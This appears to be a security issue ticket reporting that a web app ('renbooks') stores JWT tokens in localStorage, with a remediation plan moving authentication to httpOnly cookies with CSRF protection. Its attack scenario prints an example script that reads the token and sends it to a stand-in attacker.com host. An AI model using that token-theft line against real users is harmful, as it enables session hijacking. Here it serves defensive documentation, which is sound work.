# 🚨 P0 CRITICAL: JWT Token Storage Security Vulnerability

## Issue Summary
JWT authentication tokens are stored in localStorage, making them vulnerable to XSS attacks that can steal user sessions.

## Priority & Impact
- **Priority**: P0 (Critical Security Risk)
- **Severity**: High (CVSS 8.2)
- **Business Impact**: Complete account compromise possible via XSS
- **User Impact**: All authenticated users at risk

## Technical Details

### Current Vulnerable Code
**Location**: `src/hooks/useAuth.ts:45`
```typescript
// SECURITY RISK: localStorage is accessible via JavaScript
localStorage.setItem('renbooks_token', token);
const token = localStorage.getItem('renbooks_token');
```

### Root Cause Analysis
1. Frontend stores JWT in localStorage despite security audit recommendations
2. Backend sets httpOnly cookies but frontend doesn't use them
3. No CSRF protection for localStorage-based auth
4. Tokens persist indefinitely in browser storage

### Attack Scenario
```javascript
// Malicious script can steal tokens
const token = localStorage.getItem('renbooks_token');
// Send to attacker's server
fetch('https://attacker.com/steal', { body: token });
```

## Evidence from Codebase
- Security compliance audit (docs/SECURITY_COMPLIANCE_AUDIT.md) explicitly recommends httpOnly cookies
- Backend middleware sets httpOnly cookies: `server/src/routes/auth.ts:75`
- Frontend ignores cookies and uses localStorage exclusively

## Remediation Steps

### Phase 1: Immediate Fix (1-2 days)
1. **Remove localStorage usage**
   ```typescript
   // src/hooks/useAuth.ts - REMOVE these lines
   localStorage.setItem('renbooks_token', token);
   localStorage.removeItem('renbooks_token');
   ```

2. **Rely on httpOnly cookies**
   ```typescript
   // src/hooks/useAuth.ts - Authentication now relies on cookies
   const login = async (credentials: LoginCredentials) => {
     const response = await api.post('/auth/login', credentials);
     // Token automatically set in httpOnly cookie by backend
     // No frontend storage manipulation needed
   };
   ```

3. **Add CSRF protection**
   ```typescript
   // Add CSRF token to all forms that modify data
   const csrfToken = document.querySelector('meta[name="csrf-token"]')?.getAttribute('content');
   headers: { 'X-CSRF-Token': csrfToken }
   ```

### Phase 2: Backend Validation (1 day)
1. **Verify cookie configuration**
   ```typescript
   // server/src/routes/auth.ts:75 - Ensure proper cookie settings
   res.cookie('rb_token', token, {
     httpOnly: true,           // ✅ Prevent JavaScript access
     secure: config.isProduction, // ✅ HTTPS only in production
     sameSite: 'lax',          // ✅ CSRF protection
     path: '/',                // ✅ All routes
     maxAge: 7 * 24 * 60 * 60 * 1000,   // ✅ 7 days (matches JWT expiration)
   });
   ```

2. **Add token refresh endpoint**
   ```typescript
   // server/src/routes/auth.ts - Add refresh token support
   router.post('/refresh-token', authMiddleware(), async (req: any, res) => {
     const newToken = generateNewToken(req.user);
     setAuthCookie(res, newToken);
     res.json({ success: true });
   });
   ```

### Phase 3: Testing & Validation (2 days)
1. **Update authentication tests**
2. **Add security regression tests**
3. **Verify cookie behavior across browsers**

## Files to Modify
- `src/hooks/useAuth.ts` (major changes)
- `server/src/routes/auth.ts` (minor validation)
- `src/lib/api.ts` (remove token header logic)
- `tests/e2e/auth-workflow.e2e.test.ts` (update tests)

## Acceptance Criteria
- [ ] JWT tokens no longer stored in localStorage
- [ ] Authentication works via httpOnly cookies
- [ ] CSRF protection implemented for state-changing operations
- [ ] Token refresh mechanism functional
- [ ] All authentication tests pass
- [ ] Security audit tools show no localStorage token storage

## Rollback Plan
- Feature flag to switch between localStorage and cookie auth
- Comprehensive testing before full deployment
- Monitor authentication success rates post-deployment

## Timeline
- **Week 1**: Implement cookie-based authentication
- **Week 2**: Add CSRF protection and refresh tokens
- **Week 3**: Testing, validation, and deployment

## Related Issues
- SECURITY-001: Complete localStorage to cookie migration
- AUTH-002: Implement CSRF protection
- TEST-001: Update authentication test suite
